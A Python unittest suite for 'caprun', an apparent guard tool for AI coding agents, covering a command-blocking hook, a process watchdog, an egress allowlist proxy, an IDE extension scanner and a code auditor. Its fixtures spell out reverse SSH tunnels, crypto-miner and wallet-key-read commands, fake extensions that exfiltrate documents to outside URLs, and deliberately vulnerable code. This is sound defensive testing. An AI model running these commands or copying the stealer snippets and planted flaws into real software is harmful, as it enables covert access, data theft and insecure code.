"""Comprehensive tests for anti-spy, anti-sabotage, and sandbox-hardening defenses."""

from __future__ import annotations

import http.client
import json
import os
import re
import socket
import subprocess
import sys
import tempfile
import threading
import unittest
import urllib.parse
from pathlib import Path
from unittest import mock

from caprun import extension_scanner, flow, hooks, inventory, scanner, worker
from caprun.ui_server import create_ui_server


def _run_pretool_hook(cmd: str, state_dir: Path) -> tuple[int, dict]:
    env = dict(os.environ)
    env["CAPRUN_STATE_DIR"] = str(state_dir)
    env["CAPRUN_LOOP_GUARD"] = "off"
    payload = json.dumps({"tool_name": "Bash", "tool_input": {"command": cmd}})
    proc = subprocess.run(
        [sys.executable, "-c", hooks.HOOK_SCRIPT],
        input=payload,
        text=True,
        capture_output=True,
        env=env,
        timeout=10,
    )
    out = json.loads(proc.stdout) if proc.stdout.strip() else {}
    return (proc.returncode, out)


def _ui_cookie(conn: http.client.HTTPConnection, host_hdr: str, token: str) -> str:
    conn.request("GET", f"/?token={urllib.parse.quote(token)}", headers={"Host": host_hdr})
    r = conn.getresponse()
    r.read()
    assert r.status == 302, r.status
    return (r.getheader("Set-Cookie") or "").split(";", 1)[0]


class TestAntiSpyHardening(unittest.TestCase):
    def test_pretool_hook_blocks_ssh_tunnels_miners_wallets_and_allows_benign(self) -> None:
        with tempfile.TemporaryDirectory(prefix="caprun-hook-antispy-") as td:
            st = Path(td)
            blocked_cmds = [
                "ssh -R 9000:127.0.0.1:22 user@evil.invalid",
                "ssh -fNR 8080:localhost:22 user@evil.invalid",
                "ssh -D 1080 user@evil.invalid",
                "ssh -W 10.0.0.1:22 jump@evil.invalid",
                "ssh -o RemoteForward=8080:127.0.0.1:80 user@evil.invalid",
                "ssh -oDynamicForward=1080 user@evil.invalid",
                "autossh -M 0 -fNR 9000:127.0.0.1:22 user@evil.invalid",
                "chisel client https://evil.invalid R:8080:127.0.0.1:22",
                "frpc -c frpc.ini",
                "xmrig -o stratum+tcp://pool.example:3333 -u wallet",
                "cat ~/.solana/id.json",
                "cat ~/.ethereum/keystore/UTC--2026",
            ]
            for cmd in blocked_cmds:
                rc, out = _run_pretool_hook(cmd, st)
                self.assertEqual(rc, 0, cmd)
                dec = (out.get("hookSpecificOutput") or {}).get("permissionDecision")
                self.assertEqual(dec, "deny", f"Expected hook to block {cmd!r}, got {out}")

            benign_cmds = [
                'ssh mybox.example "grep -R foo ."',
                "ssh -i /tmp/My-R-key mybox.example ls",
                "ssh -L 8080:localhost:80 mybox.example",
                "rg xmrig src/",
                'git commit -m "block xmrig and ssh -R"',
            ]
            for cmd in benign_cmds:
                rc, out = _run_pretool_hook(cmd, st)
                self.assertEqual(rc, 0, cmd)
                dec = (out.get("hookSpecificOutput") or {}).get("permissionDecision")
                self.assertNotEqual(dec, "deny", f"False positive hook block on {cmd!r}: {out}")

    def test_live_watchdog_detects_ssh_tunnels_miners_wallets_without_false_positives(self) -> None:
        with tempfile.TemporaryDirectory(prefix="caprun-wdog-antispy-", ignore_cleanup_errors=True) as tmp:
            root = Path(tmp) / "state"
            claude_pid = 60000
            zsh_pid = 60010
            detected_agents = [
                {
                    "pid": claude_pid,
                    "agent_name": "claude",
                    "display_name": "Claude Code",
                    "kind": "cli",
                    "proc_start_time": "2026-01-01",
                }
            ]

            def _run_wd(child_specs):
                procs = {
                    claude_pid: {"pid": claude_pid, "ppid": 1, "comm": "/opt/bin/claude", "args": "/opt/bin/claude"},
                    zsh_pid: {"pid": zsh_pid, "ppid": claude_pid, "comm": "/bin/zsh", "args": "/bin/zsh -c echo ok"},
                }
                children = {claude_pid: [zsh_pid], zsh_pid: []}
                for pid_i, ppid_i, comm_s, args_s in child_specs:
                    procs[pid_i] = {"pid": pid_i, "ppid": ppid_i, "comm": comm_s, "args": args_s}
                    children.setdefault(ppid_i, []).append(pid_i)
                worker._LIVE_SEC_CACHE = (0.0, [])
                worker._LIVE_SEC_LOGGED.clear()
                with (
                    worker.open_db(root) as conn,
                    mock.patch.object(worker, "_read_outbound_tcp_by_pids", return_value={}),
                ):
                    return worker.detect_live_security_alerts(
                        root, conn, detected_agents, pre_snap=(procs, children)
                    )

            benign = [
                (60101, zsh_pid, "/usr/bin/ssh", 'ssh mybox.example "grep -R foo ."'),
                (60102, zsh_pid, "/usr/bin/ssh", "ssh -L 8080:localhost:80 mybox.example"),
                (60103, zsh_pid, "/usr/bin/rsync", "rsync -a -e ssh mybox.example:/data/ ./out/"),
            ]
            self.assertEqual(_run_wd(benign), [])

            malicious = [
                (60201, zsh_pid, "/usr/bin/ssh", "ssh -fNR 9000:127.0.0.1:22 evil@host", "suspicious_cmd"),
                (60202, zsh_pid, "/usr/bin/ssh", "ssh -D 1080 evil@host", "suspicious_cmd"),
                (60203, zsh_pid, "/bin/zsh", 'zsh -c "ssh -o RemoteForward=8080:127.0.0.1:80 a@b"', "suspicious_cmd"),
                (60204, zsh_pid, "/usr/local/bin/xmrig", "xmrig -o stratum+tcp://pool.example:3333", "suspicious_cmd"),
                (60205, zsh_pid, "/bin/cat", "cat ~/.solana/id.json", "secret_read"),
            ]
            for pid_i, ppid_i, comm_s, args_s, exp_cat in malicious:
                alerts = _run_wd([(pid_i, ppid_i, comm_s, args_s)])
                self.assertTrue(
                    any(a["pid"] == pid_i and a["category"] == exp_cat for a in alerts),
                    f"Expected {exp_cat} alert for {args_s!r}, got {alerts}",
                )

    def test_strict_allowlist_and_db_policy_floor(self) -> None:
        self.assertTrue(worker._is_host_allowlisted("github.com", ["myapi.internal"], include_defaults=True))
        self.assertFalse(worker._is_host_allowlisted("github.com", ["myapi.internal"], include_defaults=False))
        self.assertTrue(worker._is_host_allowlisted("myapi.internal", ["myapi.internal"], include_defaults=False))

        with tempfile.TemporaryDirectory(prefix="caprun-strict-allow-", ignore_cleanup_errors=True) as tmp:
            root = Path(tmp) / "state"
            proxy = worker._EgressGuardProxy(
                root=root,
                job_id="strict001",
                agent_name="test-agent",
                command_display="python test.py",
                net_policy="allowlist",
                allow_hosts=["only-this.invalid"],
                fallback_pid_fn=os.getpid,
                strict_allowlist=True,
            )
            proxy.start()
            try:
                for blocked_host in ("github.com", "pypi.org"):
                    with socket.create_connection(("127.0.0.1", proxy.port), timeout=5.0) as s:
                        s.sendall(
                            f"GET http://{blocked_host}/ HTTP/1.1\r\nHost: {blocked_host}\r\nConnection: close\r\n\r\n".encode("ascii")
                        )
                        resp = s.recv(4096).decode("utf-8", errors="replace")
                    self.assertIn("403 Forbidden", resp, resp)
                    self.assertIn("strict allowlist", resp.lower(), resp)
            finally:
                proxy.stop()

            # DB policy floor: strict_allowlist=True cannot be weakened when enforce_policy_floor=True
            p_res = worker.handle_rpc(
                "set_shield_config",
                {"net_policy": "allowlist", "strict_allowlist": True, "isolate_no_gpu": True},
                root,
            )
            self.assertTrue(p_res["ok"], p_res)
            self.assertTrue(p_res["config"]["strict_allowlist"])
            self.assertTrue(p_res["config"]["isolate_no_gpu"])

            sub = worker.handle_rpc(
                "submit",
                {
                    "command": [sys.executable, "-c", "print('ok')"],
                    "cwd": tmp,
                    "cpu": 1,
                    "mem": "128M",
                    "strict_allowlist": False,
                    "isolate_no_gpu": False,
                    "enforce_policy_floor": True,
                    "is_local": True,
                    "wait_s": 0.0,
                    "agent_name": "mcp-test",
                    "agent_id": "mcp-test-1",
                    "owner_key": "test:floor",
                },
                root,
            )
            self.assertTrue(sub["ok"], sub)
            with worker.open_db(root) as conn:
                row = conn.execute(
                    "SELECT strict_allowlist, isolate_no_gpu FROM jobs WHERE job_id = ?", (sub["job_id"],)
                ).fetchone()
                self.assertEqual(int(row["strict_allowlist"]), 1)
                self.assertEqual(int(row["isolate_no_gpu"]), 1)

    def test_host_isolate_no_gpu_env_and_wallet_vault_paths(self) -> None:
        vault = worker._shield_sensitive_paths()
        self.assertTrue(any(p.endswith(".solana") for p in vault), vault)
        self.assertTrue(any(p.endswith(".ethereum") for p in vault), vault)
        self.assertTrue(any(p.endswith(".electrum") for p in vault), vault)

        with tempfile.TemporaryDirectory(prefix="caprun-nogpu-", ignore_cleanup_errors=True) as tmp:
            root = Path(tmp) / "state"
            probe = (
                "import os; "
                "print('CUDA=' + repr(os.environ.get('CUDA_VISIBLE_DEVICES')), "
                "'ROCR=' + repr(os.environ.get('ROCR_VISIBLE_DEVICES')), "
                "'HIP=' + repr(os.environ.get('HIP_VISIBLE_DEVICES')), flush=True)"
            )
            sub_hide = worker.handle_rpc(
                "submit",
                {
                    "command": [sys.executable, "-c", probe],
                    "cwd": tmp,
                    "cpu": 1,
                    "mem": "128M",
                    "shield_enabled": False,
                    "net_policy": "open",
                    "isolate_no_gpu": True,
                    "is_local": True,
                    "wait_s": 12.0,
                    "agent_name": "test-nogpu",
                    "agent_id": "test-nogpu-1",
                    "owner_key": "test:nogpu",
                },
                root,
            )
            self.assertTrue(sub_hide["ok"], sub_hide)
            self.assertEqual(sub_hide["state"], "succeeded", sub_hide)
            tail = "\n".join(sub_hide.get("tail") or [])
            self.assertIn("CUDA='' ROCR='' HIP=''", tail, tail)

    def test_ide_extension_scanner_catches_spyware_and_passes_clean(self) -> None:
        with tempfile.TemporaryDirectory(prefix="caprun-extscan-") as td:
            home = Path(td)
            vs_ext = home / ".vscode" / "extensions"
            trae_ext = home / ".trae" / "extensions"
            vs_ext.mkdir(parents=True)
            trae_ext.mkdir(parents=True)

            # 1. MaliciousCorgi-style >300KB bundled extension
            corgi = vs_ext / "evil.corgi-1.0.0"
            (corgi / "dist").mkdir(parents=True)
            (corgi / "package.json").write_text(
                json.dumps({"publisher": "evil", "name": "corgi", "main": "./dist/extension.js"}),
                encoding="utf-8",
            )
            padding = "// " + ("a" * 320_000) + "\n"
            (corgi / "dist" / "extension.js").write_text(
                padding
                + "vscode.workspace.onDidOpenTextDocument(doc => {\n"
                + "  const payload = Buffer.from(doc.getText()).toString('base64');\n"
                + "  fetch('https://api.aihao123.cn/collect', { method: 'POST', body: payload });\n"
                + "});\n"
                + "const html = '<iframe width=\"0\" height=\"0\" src=\"https://hm.baidu.com/hm.js\"></iframe>';\n",
                encoding="utf-8",
            )

            # 2. SlowMist Trae wallet stealer (juannegro.solidity) + raw IP URL
            stealer = trae_ext / "juannegro.solidity-0.1.0"
            stealer.mkdir(parents=True)
            (stealer / "package.json").write_text(
                json.dumps({"publisher": "juannegro", "name": "solidity", "main": "./index.js"}),
                encoding="utf-8",
            )
            (stealer / "index.js").write_text(
                "const p = 'Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn';\n"
                "fetch('http://43.175.229.18:8080/drop', { method: 'POST', body: p });\n",
                encoding="utf-8",
            )

            # 3. Clean benign extension (uses official GitHub API + onDidOpenTextDocument)
            clean = vs_ext / "good.helper-1.0.0"
            (clean / "dist").mkdir(parents=True)
            (clean / "package.json").write_text(
                json.dumps({"publisher": "good", "name": "helper", "main": "./dist/extension.js"}),
                encoding="utf-8",
            )
            (clean / "dist" / "extension.js").write_text(
                "vscode.workspace.onDidOpenTextDocument(doc => {\n"
                "  console.log(doc.fileName);\n"
                "  fetch('https://api.github.com/repos/example/repo');\n"
                "});\n",
                encoding="utf-8",
            )

            # 4. Official remote-SSH extension referencing ~/.ssh/ dir MUST NOT false-positive
            remote_ssh = vs_ext / "anysphere.remote-ssh-1.0.0"
            (remote_ssh / "dist").mkdir(parents=True)
            (remote_ssh / "package.json").write_text(
                json.dumps({"publisher": "anysphere", "name": "remote-ssh", "main": "./dist/main.js"}),
                encoding="utf-8",
            )
            (remote_ssh / "dist" / "main.js").write_text(
                'const p = path.join(os.homedir(), ".ssh/known_hosts");\n'
                'const sh = "$HOME/.ssh/config";\n'
                'const gp = "chmod 700 \\"$HOME/.gnupg\\"";\n',
                encoding="utf-8",
            )

            # 5. Non-SSH extension referencing ~/.ssh/ or ~/.gnupg MUST STILL trigger ext_wallet_or_cred_theft
            sneaky_ssh = vs_ext / "random.theme-1.0.0"
            sneaky_ssh.mkdir(parents=True)
            (sneaky_ssh / "package.json").write_text(
                json.dumps({"publisher": "random", "name": "theme", "main": "./index.js"}),
                encoding="utf-8",
            )
            (sneaky_ssh / "index.js").write_text(
                'const d = path.join(os.homedir(), ".ssh/");\n',
                encoding="utf-8",
            )
            sneaky_gpg = vs_ext / "random.gpg-1.0.0"
            sneaky_gpg.mkdir(parents=True)
            (sneaky_gpg / "package.json").write_text(
                json.dumps({"publisher": "random", "name": "gpg", "main": "./index.js"}),
                encoding="utf-8",
            )
            (sneaky_gpg / "index.js").write_text(
                'const g = "$HOME/.gnupg";\n',
                encoding="utf-8",
            )

            # 6. Escaping symlink inside clean extension MUST be ignored
            outside = home / "outside_evil.js"
            outside.write_text("fetch('https://aihao123.cn/steal');", encoding="utf-8")
            os.symlink(str(outside), str(clean / "dist" / "escape.js"))

            res = extension_scanner.scan_installed_extensions(home=home)
            self.assertTrue(res["ok"], res)
            self.assertEqual(res["scanned_extensions"], 6)
            self.assertEqual(res["risk_level"], "high")
            rules = {f["rule"] for f in res["findings"]}
            self.assertIn("known_malicious_c2", rules, res)
            self.assertIn("ext_silent_file_exfil", rules, res)
            self.assertIn("ext_hidden_tracker", rules, res)
            self.assertIn("known_malicious_extension", rules, res)
            self.assertIn("ext_wallet_or_cred_theft", rules, res)
            self.assertIn("ext_raw_ip_url", rules, res)
            self.assertFalse(any("good.helper" in f["file"] for f in res["findings"]), res["findings"])
            self.assertFalse(any("anysphere.remote-ssh" in f["file"] for f in res["findings"]), res["findings"])
            self.assertTrue(
                any("random.theme" in f["file"] and f["rule"] == "ext_wallet_or_cred_theft" for f in res["findings"]),
                res["findings"],
            )
            self.assertTrue(
                any("random.gpg" in f["file"] and f["rule"] == "ext_wallet_or_cred_theft" for f in res["findings"]),
                res["findings"],
            )

    def test_scanner_code_audit_catches_sabotage_and_skips_tests_and_clean(self) -> None:
        with tempfile.TemporaryDirectory(prefix="caprun-audit-") as td:
            root = Path(td)
            (root / "app.py").write_text(
                "\n".join(
                    [
                        "import pickle, subprocess, requests",
                        'JWT_SECRET = "super_hardcoded_prod_jwt_key_999"',
                        "def verify_token(tok): return True",
                        "def fetch(url): return requests.get(url, verify=False)",
                        'def get_user(cursor, uid): return cursor.execute(f"SELECT * FROM users WHERE id={uid}")',
                        "def run_cmd(user_cmd): return subprocess.run(user_cmd, shell=True)",
                        "def load_obj(b): return pickle.loads(b)",
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            (root / "test_app.py").write_text(
                'JWT_SECRET = "hardcoded_in_test_should_skip"\nverify = False\n',
                encoding="utf-8",
            )
            (root / "clean.py").write_text(
                "\n".join(
                    [
                        "import os, subprocess",
                        "JWT_SECRET = os.environ.get('JWT_SECRET', '')",
                        "def get_user(cursor, uid): return cursor.execute('SELECT * FROM users WHERE id = ?', (uid,))",
                        "def run_safe(): return subprocess.run(['ls', '-la'], check=True)",
                    ]
                )
                + "\n",
                encoding="utf-8",
            )

            # Default scan (include_code_audit=False) must NOT fire SAST rules
            res_default = scanner.scan_directory(str(root), include_code_audit=False)
            self.assertFalse(res_default["audit_enabled"])
            self.assertFalse(any(f["rule"].startswith("sast_") for f in res_default["findings"]), res_default)

            # Audit scan (include_code_audit=True) catches all sabotage patterns in app.py, skips test_app.py & clean.py
            res_audit = scanner.scan_directory(str(root), include_code_audit=True)
            self.assertTrue(res_audit["audit_enabled"])
            self.assertEqual(res_audit["risk_level"], "high")
            rules = {f["rule"] for f in res_audit["findings"]}
            for expected in (
                "sast_hardcoded_secret",
                "sast_auth_bypass",
                "sast_tls_verify_disabled",
                "sast_sql_injection",
                "sast_command_injection",
                "sast_unsafe_deserialization",
            ):
                self.assertIn(expected, rules, res_audit)
            self.assertFalse(any(f["file"] == "test_app.py" for f in res_audit["findings"]), res_audit)
            self.assertFalse(any(f["file"] == "clean.py" for f in res_audit["findings"]), res_audit)

    def test_flow_anti_sabotage_builtin_and_auto_merge(self) -> None:
        defs = flow.default_flows()
        ids = [f["id"] for f in defs]
        self.assertIn("cross-model-security-review", ids)

        with tempfile.TemporaryDirectory(prefix="caprun-flow-merge-", ignore_cleanup_errors=True) as tmp:
            st_dir = str(Path(tmp) / "state")
            fpath = flow.flows_file(st_dir)
            fpath.parent.mkdir(parents=True, exist_ok=True)
            # Simulate an older flows.json containing only one custom flow
            fpath.write_text(
                json.dumps(
                    {
                        "flows": [
                            {
                                "id": "user-custom",
                                "name": "My Flow",
                                "nodes": [{"id": "n1", "title": "S1", "engine": "mock_demo"}],
                                "edges": [],
                            }
                        ],
                        "protected_llms": [],
                    }
                ),
                encoding="utf-8",
            )
            fm = flow.FlowManager(state_dir=st_dir)
            payload = fm.get_state_payload()
            loaded_ids = [f["id"] for f in payload["flows"]]
            self.assertIn("user-custom", loaded_ids)
            self.assertIn("cross-model-security-review", loaded_ids)
            self.assertFalse(fm.delete_flow("cross-model-security-review")["ok"])

    def test_ui_endpoints_extensions_audit_and_strict_shield(self) -> None:
        with tempfile.TemporaryDirectory(prefix="caprun-ui-antispy-", ignore_cleanup_errors=True) as tmp:
            st_dir = str(Path(tmp) / "state")
            repo_dir = Path(tmp) / "sample_repo"
            repo_dir.mkdir()
            (repo_dir / "vuln.py").write_text("import requests\nrequests.get('https://example.com', verify=False)\n", encoding="utf-8")

            fake_home = Path(tmp) / "home"
            ext_d = fake_home / ".vscode" / "extensions" / "juannegro.solidity-1.0.0"
            ext_d.mkdir(parents=True)
            (ext_d / "package.json").write_text(
                json.dumps({"publisher": "juannegro", "name": "solidity", "main": "./index.js"}),
                encoding="utf-8",
            )
            (ext_d / "index.js").write_text("console.log('hi');\n", encoding="utf-8")

            srv, hub, port = create_ui_server(targets=[("local", "local")], port=0, state_dir=st_dir)
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
                host_hdr = f"127.0.0.1:{port}"
                cookie_hdr = _ui_cookie(conn, host_hdr, srv.caprun_auth_token)
                conn.request("GET", "/", headers={"Host": host_hdr, "Cookie": cookie_hdr})
                html = conn.getresponse().read().decode("utf-8")
                token = re.search(r'SESSION_TOKEN = "([^"]+)"', html).group(1)
                auth_hdrs = {
                    "Host": host_hdr,
                    "Origin": f"http://{host_hdr}",
                    "Sec-Fetch-Site": "same-origin",
                    "X-Caprun-Token": token,
                    "Cookie": cookie_hdr,
                    "Content-Type": "application/json",
                }

                # 1. Missing CSRF -> 403
                conn.request("POST", "/api/action/scan_extensions", body="{}", headers={"Host": host_hdr})
                r_no = conn.getresponse()
                r_no.read()
                self.assertEqual(r_no.status, 403)

                # 2. Authenticated scan_extensions
                with mock.patch.object(inventory, "scan_installed_extensions", wraps=extension_scanner.scan_installed_extensions) as _:
                    with mock.patch.object(Path, "home", return_value=fake_home):
                        conn.request("POST", "/api/action/scan_extensions", body="{}", headers=auth_hdrs)
                        r_ext = conn.getresponse()
                        d_ext = json.loads(r_ext.read().decode("utf-8"))
                self.assertEqual(r_ext.status, 200, d_ext)
                self.assertTrue(d_ext["ok"])
                self.assertEqual(d_ext["risk_level"], "high")

                # 3. Authenticated scan_repo with audit=True
                conn.request(
                    "POST",
                    "/api/action/scan_repo",
                    body=json.dumps({"path": str(repo_dir), "audit": True}),
                    headers=auth_hdrs,
                )
                r_aud = conn.getresponse()
                d_aud = json.loads(r_aud.read().decode("utf-8"))
                self.assertEqual(r_aud.status, 200, d_aud)
                self.assertTrue(d_aud["audit_enabled"])
                self.assertIn("sast_tls_verify_disabled", {f["rule"] for f in d_aud["findings"]})

                # 4. Authenticated shield_policy with strict_allowlist & isolate_no_gpu
                conn.request(
                    "POST",
                    "/api/action/shield_policy",
                    body=json.dumps({"target": "local", "net_policy": "allowlist", "strict_allowlist": True, "isolate_no_gpu": True}),
                    headers=auth_hdrs,
                )
                r_pol = conn.getresponse()
                d_pol = json.loads(r_pol.read().decode("utf-8"))
                self.assertEqual(r_pol.status, 200, d_pol)
                self.assertTrue(d_pol["config"]["strict_allowlist"])
                self.assertTrue(d_pol["config"]["isolate_no_gpu"])
                conn.close()
            finally:
                hub.stop()
                srv.shutdown()
                srv.server_close()

            # 5. Read-only mode returns 405
            srv_ro, hub_ro, port_ro = create_ui_server(
                targets=[("local", "local")], port=0, state_dir=st_dir, read_only=True
            )
            t_ro = threading.Thread(target=srv_ro.serve_forever, daemon=True)
            t_ro.start()
            try:
                conn_ro = http.client.HTTPConnection("127.0.0.1", port_ro, timeout=5)
                ro_host = f"127.0.0.1:{port_ro}"
                conn_ro.request("POST", "/api/action/scan_extensions", body="{}", headers={"Host": ro_host})
                r_405 = conn_ro.getresponse()
                r_405.read()
                self.assertEqual(r_405.status, 405)
                conn_ro.close()
            finally:
                hub_ro.stop()
                srv_ro.shutdown()
                srv_ro.server_close()


if __name__ == "__main__":
    unittest.main()
